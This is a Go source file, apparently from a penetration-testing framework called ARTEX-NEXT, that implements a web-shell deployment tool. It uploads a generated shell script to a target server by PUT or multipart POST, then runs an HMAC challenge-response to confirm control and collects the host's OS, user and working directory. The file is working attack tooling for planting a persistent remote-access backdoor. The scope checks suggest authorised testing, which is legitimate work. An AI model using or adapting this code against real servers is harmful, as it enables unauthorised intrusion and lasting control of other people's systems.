package next

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/base64"
	"fmt"
	"io"
	"mime/multipart"
	"net/http"
	"net/url"
	"regexp"
	"strings"
	"time"
)

var webShellArtifactIDPattern = regexp.MustCompile(`^[0-9a-f]{32}$`)
var webShellFileFieldPattern = regexp.MustCompile(`^[A-Za-z_][A-Za-z0-9_.-]{0,63}$`)

// webShellDeployReal uploads a generated management script and then proves that
// the resulting endpoint holds the matching token digest by verifying a fresh
// HMAC challenge-response. Upload HTTP 2xx alone is never reported as control.
func webShellDeployReal(ctx context.Context, args map[string]any) (any, []any, error) {
	artifactID := strings.TrimSpace(argString(args, "artifact_id"))
	if !webShellArtifactIDPattern.MatchString(artifactID) {
		return nil, nil, fmt.Errorf("%w: artifact_id 须为 webshell_generate 返回的 32 位小写十六进制 ID", ErrParamInvalid)
	}
	artifact, ok := webShellArtifactVault.get(artifactID)
	if !ok {
		return nil, nil, fmt.Errorf("%w: artifact_id 不存在、已过期或当前进程已重启，请先重新生成", ErrParamInvalid)
	}
	target, err := webShellDeploymentURL(argString(args, "target"))
	if err != nil {
		return nil, nil, fmt.Errorf("webshell_deploy: target %w", err)
	}
	verifyURL := target
	if raw := strings.TrimSpace(argString(args, "verify_url")); raw != "" {
		verifyURL, err = webShellDeploymentURL(raw)
		if err != nil {
			return nil, nil, fmt.Errorf("webshell_deploy: verify_url %w", err)
		}
	}
	if webShellOrigin(target) != webShellOrigin(verifyURL) {
		return nil, nil, fmt.Errorf("%w: verify_url 须与 target 同源，不接受跨域回执", ErrParamInvalid)
	}
	method := strings.ToLower(strings.TrimSpace(argString(args, "upload_method")))
	if method == "" {
		method = "put"
	}
	if method != "put" && method != "post" {
		return nil, nil, fmt.Errorf("%w: upload_method 仅支持 put 或 post", ErrParamInvalid)
	}
	field := strings.TrimSpace(argString(args, "file_field"))
	if field == "" {
		field = "file"
	}
	if !webShellFileFieldPattern.MatchString(field) {
		return nil, nil, fmt.Errorf("%w: file_field 须为 1-64 位表单字段名", ErrParamInvalid)
	}
	timeoutSec := 30
	if rawTimeout, present := args["timeout_sec"]; present {
		value, ok := rawTimeout.(int)
		if !ok {
			return nil, nil, fmt.Errorf("%w: timeout_sec 须为整数", ErrParamInvalid)
		}
		timeoutSec = value
	}
	if timeoutSec < 1 || timeoutSec > 300 {
		return nil, nil, fmt.Errorf("%w: timeout_sec 须在 1-300 之间", ErrParamInvalid)
	}

	var body io.Reader = bytes.NewReader(artifact.Source)
	contentType := "application/octet-stream"
	if method == "post" {
		var form bytes.Buffer
		writer := multipart.NewWriter(&form)
		part, err := writer.CreateFormFile(field, artifact.Filename)
		if err != nil {
			return nil, nil, fmt.Errorf("webshell_deploy: 构建上传表单失败")
		}
		if _, err := part.Write(artifact.Source); err != nil {
			return nil, nil, fmt.Errorf("webshell_deploy: 写入上传表单失败")
		}
		if err := writer.Close(); err != nil {
			return nil, nil, fmt.Errorf("webshell_deploy: 结束上传表单失败")
		}
		body = &form
		contentType = writer.FormDataContentType()
	}

	scope, _ := scopeOrErr(ctx, "webshell_deploy")
	base := SafeHTTPClient(scope, 0, 0)
	transport := base.Transport
	if tr, ok := transport.(*http.Transport); ok {
		defer tr.CloseIdleConnections()
	}
	client := &http.Client{
		Transport: transport,
		CheckRedirect: func(*http.Request, []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
	runCtx, cancel := context.WithTimeout(ctx, time.Duration(timeoutSec)*time.Second)
	defer cancel()
	req, err := http.NewRequestWithContext(runCtx, strings.ToUpper(method), target.String(), body)
	if err != nil {
		return nil, nil, fmt.Errorf("webshell_deploy: 构建上传请求失败")
	}
	req.Header.Set("Content-Type", contentType)
	req.Header.Set("Accept", "*/*")
	req.Header.Set("Cache-Control", "no-store")
	req.Header.Set("User-Agent", "ARTEX-NEXT-WebShell-Deploy/1.0")
	resp, err := client.Do(req)
	if err != nil {
		return nil, nil, fmt.Errorf("webshell_deploy: 上传请求失败: %s", webShellScrub(artifact.Token, err.Error()))
	}
	defer resp.Body.Close()
	preview, _ := io.ReadAll(io.LimitReader(resp.Body, 2048))
	_, _ = io.Copy(io.Discard, io.LimitReader(resp.Body, 64*1024))
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		if resp.StatusCode >= 300 && resp.StatusCode < 400 {
			return nil, nil, fmt.Errorf("webshell_deploy: 上传返回 HTTP %d，未跟随重定向", resp.StatusCode)
		}
		return nil, nil, fmt.Errorf("webshell_deploy: 上传失败，HTTP %d", resp.StatusCode)
	}

	nonce := make([]byte, 24)
	if _, err := rand.Read(nonce); err != nil {
		return nil, nil, fmt.Errorf("webshell_deploy: 无法生成控制验证随机数")
	}
	challenge := base64.RawURLEncoding.EncodeToString(nonce)
	verifyRaw, _, err := webshellSessionReal(ctx, map[string]any{
		"access_token": artifact.Token,
		"target":       verifyURL.String(),
		"action":       "ping",
		"challenge":    challenge,
		"timeout_sec":  timeoutSec,
	})
	if err != nil {
		return nil, nil, fmt.Errorf("webshell_deploy: 上传返回 HTTP %d，但控制验证失败: %s", resp.StatusCode, webShellScrub(artifact.Token, err.Error()))
	}
	verification, ok := verifyRaw.(map[string]any)
	if !ok {
		return nil, nil, fmt.Errorf("webshell_deploy: 上传后未得到有效控制回执")
	}
	verified, _ := verification["control_verified"].(bool)
	refs, _ := verification["evidence_refs"].([]any)
	if !verified || len(refs) == 0 {
		return nil, nil, fmt.Errorf("webshell_deploy: 上传后控制回执未通过验证")
	}

	endpoint := verifyURL.Scheme + "://" + verifyURL.Host + verifyURL.EscapedPath()
	result := map[string]any{
		"ok": true, "artifact_id": artifact.ID, "artifact_sha256": artifact.Digest,
		"filename": artifact.Filename, "language": artifact.Language,
		"upload_method": method, "upload_status": resp.StatusCode,
		"response_preview": webShellScrub(artifact.Token, webShellDeploymentPreview(preview)),
		"endpoint":         endpoint, "control_verified": true, "evidence_refs": refs,
	}
	for _, key := range []string{"os", "runtime", "user", "cwd", "proof_algorithm"} {
		if value, ok := verification[key]; ok {
			result[key] = value
		}
	}
	findings := []any{
		map[string]any{
			"type": "webshell_deployed", "artifact_id": artifact.ID, "artifact_sha256": artifact.Digest,
			"language": artifact.Language, "filename": artifact.Filename, "endpoint": endpoint,
			"http_status": resp.StatusCode, "control_verified": true, "evidence_refs": refs,
		},
		map[string]any{
			"type": "webshell_control_verified", "endpoint": endpoint, "runtime": result["runtime"],
			"proof_algorithm": "HMAC-SHA256", "evidence_refs": refs,
		},
	}
	return result, findings, nil
}

func webShellDeploymentURL(raw string) (*url.URL, error) {
	u, err := url.Parse(strings.TrimSpace(raw))
	if err != nil || u.Host == "" || u.User != nil || u.Opaque != "" || u.RawQuery != "" || u.Fragment != "" {
		return nil, fmt.Errorf("%w: 须为不含用户信息、查询串或片段的 http(s) 端点", ErrParamInvalid)
	}
	u.Scheme = strings.ToLower(u.Scheme)
	if u.Scheme != "http" && u.Scheme != "https" {
		return nil, fmt.Errorf("%w: 仅支持 http 或 https 端点", ErrParamInvalid)
	}
	if u.Path == "" {
		u.Path = "/"
	}
	return u, nil
}

func webShellOrigin(u *url.URL) string {
	port := u.Port()
	if port == "" {
		if u.Scheme == "https" {
			port = "443"
		} else {
			port = "80"
		}
	}
	return strings.ToLower(u.Scheme) + "://" + strings.ToLower(u.Hostname()) + ":" + port
}

func webShellDeploymentPreview(raw []byte) string {
	if len(raw) == 0 {
		return ""
	}
	truncated := len(raw) > 512
	if truncated {
		raw = raw[:512]
	}
	text := strings.Map(func(r rune) rune {
		if r < 0x20 || r == 0x7f {
			return ' '
		}
		return r
	}, strings.ToValidUTF8(string(raw), ""))
	text = strings.TrimSpace(text)
	if truncated {
		text += "…"
	}
	return text
}
